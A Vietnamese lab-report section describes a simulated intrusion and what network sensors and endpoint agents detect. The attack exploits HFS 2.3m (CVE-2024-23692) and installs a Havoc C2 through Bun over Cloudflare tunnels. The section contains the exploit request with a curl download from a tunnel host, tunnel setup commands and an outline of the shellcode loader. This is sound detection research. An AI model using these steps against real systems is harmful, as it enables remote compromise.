# Mục 4.9 cho báo cáo (Word): Kịch bản 9 — Mô phỏng HTTPS: network thấy gì, agent thấy gì

Bổ sung chương 4, **sau mục 4.8** (báo cáo hiện có 4.1–4.8: 4.7 "Phát hiện SYN flood",
4.8 "Điều tra lỗi 502 và quản lý case"), nên mục này đánh số **4.9**. Phần "Ghi chú cho người duyệt" không đưa vào báo cáo.

Ảnh dùng: `evidence/s7-03-poc.png` … `evidence/s7-07-so-alerts.png` (Hình 4.9-1…4.9-5). Số liệu chi tiết:
`src/scenarios/s7/doc-4.7.md`, `readme.md`, `evidence/s7-findings.md`.

---

## 4.9. Kịch bản 9: Mô phỏng HTTPS — network thấy gì, agent thấy gì

### 4.9.1. Mục tiêu

Khi kẻ tấn công đưa **toàn bộ hạ tầng** (file server + C2) ra sau **HTTPS** (Cloudflare Quick Tunnel), câu hỏi đặt ra
cho người phòng thủ là: cảm biến mạng còn thấy gì, và agent trên máy thấy gì? Kịch bản này trả lời bằng một chuỗi
xâm nhập thật: khai thác web server **HFS 2.3m** trên Windows 10 (CVE-2024-23692), nạp C2 **Havoc** bằng **Bun**
(runtime JavaScript có chữ ký số — BYOSI), rồi kiểm tra session qua HTTPS.

- Nạn nhân: **Windows 10** (DESKTOP-A0IFTCS) chạy HFS 2.3m cổng 80, Sysmon + Elastic Agent.
- Kẻ tấn công: **Ubuntu 24.04 WSL2** trên chính máy host (không dùng Kali); staging + C2 public qua Cloudflare tunnel.
- Câu hỏi điều tra: khi mọi thứ đi HTTPS thì **Suricata/Zeek/PCAP** còn bắt được gì (DNS? TLS metadata? nội dung?),
  và **Sysmon/Elastic Agent** thấy gì (command line, tiến trình)?

Kỹ thuật ATT&CK: **T1190** Exploit Public-Facing Application; **T1059.007** JavaScript (Bun); **T1105** Ingress Tool
Transfer; **T1071.001** Web Protocols; **T1573** Encrypted Channel.

### 4.9.2. Ngữ cảnh và Mô hình triển khai

Lab dùng hai dải: **VMnet2** `192.168.100.0/24` — cảm biến ens224 thấy mọi gói trên dải này; và **VMnet8**
`192.168.182.0/24` — nạn nhân dùng NIC này làm **default route** ra Internet (gateway `192.168.182.2`) và tới
Elasticsearch/Fleet. Nạn nhân có NIC VMnet2 tĩnh `192.168.100.130/24` (DNS `192.168.100.1`) — DNS query vì vậy đi
qua NIC VMnet2 → cảm biến thấy; còn **TLS/HTTPS tới Cloudflare đi theo default route VMnet8 (NAT)** → cảm biến
**không** thấy.

| Thành phần | Vai trò |
|---|---|
| Windows 10 (192.168.100.130 / 192.168.182.130) | HFS :80, Sysmon + Elastic Agent, Default route qua VMnet8 |
| Security Onion (192.168.182.10, ens224) | Suricata, Zeek, PCAP trên VMnet2 |
| WSL2 Ubuntu 24.04 (172.22.72.179) | attacker: PoC HFS, staging :8080, Havoc :443 |
| Cloudflare Quick Tunnel | staging `https://<x>.trycloudflare.com` → localhost:8080; C2 `https://<y>.trycloudflare.com` → 172.22.72.179:443 |

**Mô hình:** kẻ tấn công gọi PoC tới `http://192.168.100.130/?search=...` (HTTP plaintext trên VMnet2 → cảm biến thấy
request khai thác); sau đó mọi thứ (tải stage/bun/loader/shellcode và C2) đều là **HTTPS tới Cloudflare**
(qua hostname tunnel).

### 4.9.3. Quy trình triển khai

#### 4.9.3.1. Chuẩn bị nạn nhân

Cài HFS 2.3m, bật Server cổng 80 dưới user `windows`. Giữ Sysmon + Elastic Agent. License trial Elastic hết hạn
29/12/2026 nên Elastic Defend không còn sinh alert trong lần chạy 02/01; phần "agent" của kịch bản vì vậy dựa
vào Sysmon và `endpoint.events.process`.

#### 4.9.3.2. Hạ tầng tấn công qua Cloudflare tunnel

Trên WSL2:

    cd ~/s7stage && python -m http.server 8080           # staging
    cloudflared tunnel --url http://localhost:8080        # staging tunnel
    cloudflared tunnel --url https://172.22.72.179:443    # C2 (Havoc)

Cloudflare trả về hai hostname dạng `https://<...>.trycloudflare.com` — một cho staging, một cho C2.

Havoc listener: **Hosts = hostname tunnel C2**, PortBind/PortConn 443; sinh Demon từ listener → `demon.x64.bin` →
`xor_pack.py` → `demon.x64.bin.xor` (XOR key `S7K3y-2026`). `stage.bat` có **một biến** `BASE` (URL tunnel staging) —
mỗi lần tạo tunnel mới chỉ sửa dòng này; `bun_loader.js` nhận URL shellcode qua `process.argv[2]`; `stage.bat` tự
detach + chống chạy chồng + tự xoá lock quá 120s.

#### 4.9.3.3. Khai thác và cài C2 (HTTPS)

1. PoC gửi **1 request GET** tới HFS (SSTI CVE-2024-23692): tham số `cmd=cmd /c curl.exe -s -o C:\Users\windows\stage.bat https://<staging>.trycloudflare.com/stage.bat`, `search=...{.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}`.
2. `stage.bat` tải (HTTPS) Bun + loader + shellcode; chạy `bun.exe run bun_loader.js https://<staging>.trycloudflare.com/demon.x64.bin.xor`.
3. Bun FFI giải mã XOR, `VirtualAllocExNuma` RWX, `memcpy`, gọi shellcode qua callback `EnumUILanguagesW`.
4. Demon kết nối C2 qua **HTTPS** tới hostname tunnel C2.

*Hình 4.9-1: PoC HFS — `--show` trả `desktop-a0iftcs\windows` (evidence/s7-03-poc.png).*
*Hình 4.9-2: Log staging — các GET qua HTTPS tunnel (evidence/s7-04-flow.png).*

#### 4.9.3.4. Kiểm tra session C2

Havoc client: Agent **34F90928** authenticated as `DESKTOP-A0IFTCS\windows`, Internal `192.168.182.130`, Process
`bun.exe\7116`. Các hành động (giờ hiển thị GMT+7): `screenshot` 10:59:22; `download C:\Users\windows\bun_loader.js`
(1,82 kB); `whoami` (BOF, không tạo cmd.exe) 11:13:20; `bofbelt` 11:14:14 (Win10 Education 19045, IsLocalAdmin, High
Mandatory Level, AV/EDR: Windows Defender + Elastic Security, UAC bật).

*Hình 4.9-3: Havoc client — session bun.exe PID 7116 + screenshot (evidence/s7-05-session-download.png).*
*Hình 4.9-4: Havoc console — session 34F90928, download bun_loader.js, whoami (evidence/s7-06-whoami.png).*

#### 4.9.3.5. Truy vấn kiểm chứng (Hunt/ES)

    event.dataset: "zeek.dns" and dns.query.name: *trycloudflare*
    event.dataset: "zeek.ssl" and source.ip: 192.168.100.130          → 0
    event.dataset: "zeek.conn" and source.ip: 192.168.100.130 and destination.port: 443 → 0
    rule.name: "ET INFO Observed DNS Query to Commonly Abused Cloudflare Domain (trycloudflare.com)" → 5
    rule.name: "ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)" → 24
    event.code: 1 and process.command_line: *trycloudflare*           (Sysmon)

### 4.9.4. Kết quả và đánh giá

Số liệu đo ngày **02/01/2027** (các mốc UTC trong ngoặc), lọc theo nạn nhân 192.168.100.130 (nguồn hoặc đích):

| Lớp | Thấy gì | Số liệu / bằng chứng |
|---|---|---|
| Network — DNS | **Thấy** truy vấn DNS tới `sperm-buys-spouse-does.trycloudflare.com` | 5 bản ghi `zeek.dns` (03:30:44–03:34:55Z); 5 alert Suricata *ET INFO Observed DNS Query to Commonly Abused Cloudflare Domain* |
| Network — khai thác | **Thấy** request HFS đi HTTP plaintext trên VMnet2 | 24 alert *ET CVE-2024-23692*, 25 *Rejetto HTTP File Server Response*, 17 *SimpleHTTP ServerBanner*, 16 *curl User-Agent to Dotted Quad*, 2 *PowerShell NoProfile…* — tổng **89 alert / 6 nhóm** (cửa sổ 1 giờ; các alert 03:21–03:54Z) |
| Network — TLS/HTTPS | **Không thấy** nội dung, thậm chí không có bản ghi TLS | `zeek.ssl` = 0 (cả ngày 02/01), `zeek.conn` port 443 từ nạn nhân = 0 — vì HTTPS đi default route VMnet8 |
| Agent — Sysmon | **Thấy** command line và tiến trình | `cmd /c curl -s -o C:\Users\windows\stage.bat https://…trycloudflare.com/stage.bat`; `curl.exe`; `bun.exe run bun_loader.js …`; các process event `endpoint.events.process` vẫn ghi |
| Agent — lệnh qua BOF | **Không** sinh command line mới (không có tiến trình con) | `whoami`/`bofbelt` chạy trong `bun.exe` — Sysmon không thấy; cần alert hành vi/EDR mới thấy |
| C2 session | Havoc: Agent 34F90928, `bun.exe\7116`, Internal 192.168.182.130 | screenshot, download bun_loader.js 1,82 kB, whoami (High Mandatory Level) |

*Hình 4.9-5: SO Alerts 1 giờ — 89 alert / 6 nhóm (evidence/s7-07-so-alerts.png).*

#### 4.9.4.1. Kết luận — network thấy gì

Với HTTPS, network **không còn thấy nội dung** (không TLS metadata trong lab
này vì route qua VMnet8), nhưng **không phải tàng hình**: DNS truy vấn tới domain tunnel (5 alert) và request khai
thác HFS đi plaintext (24 alert CVE + 25 Rejetto response) vẫn bị bắt; nếu nạn nhân đi Internet qua VMnet2/portproxy
thì cả TLS (SNI, JA3, cert) sẽ hiện.

#### 4.9.4.2. Kết luận — agent thấy gì

Agent cho biết **phần mà network không thấy**: command line đầy đủ
(URL tunnel Cloudflare), tiến trình `curl.exe` → `bun.exe`, tham số loader; nhưng lệnh chạy qua BOF trong `bun.exe`
không sinh command line — Sysmon mù ở đó.

#### 4.9.4.3. Kết luận chung

HTTPS không xoá dấu vết, chỉ chuyển dấu vết ra chỗ khác; **hai lớp bổ sung nhau** — network bắt
DNS/khai thác plaintext, agent bắt process + command line. Vì vậy không thể chỉ dựa vào một lớp.

### 4.9.5. Giới hạn

- HTTPS tới Cloudflare đi default route VMnet8 nên cảm biến ens224 **không** có TLS (zeek.ssl = 0, conn 443 = 0);
  muốn thấy TLS metadata phải dùng portproxy 192.168.100.1:443 → WSL hoặc cho nạn nhân ra Internet qua VMnet2.
- License Elastic trial hết hạn 29/12/2026 → alert EDR (Defend) không còn trong lần chạy 02/01; phần agent dựa vào
  Sysmon + endpoint.events.process.
- Discovery đã chạy (screenshot, whoami, bofbelt, download 1 file); exfil dữ liệu lớn chưa chạy.

## Ghi chú cho người duyệt (không đưa vào báo cáo)

- Số liệu lấy từ ES trên sensor 192.168.182.10 ngày 02/01/2027; số alert SO: 89 (6 nhóm) trong 1 giờ; zeek.dns 5
  bản ghi domain trycloudflare; zeek.ssl 0 và zeek.conn 443 = 0.
- Đây là mục trả lời yêu cầu "mô phỏng HTTPS: network thấy gì, agent thấy gì" (ticket giải trình).
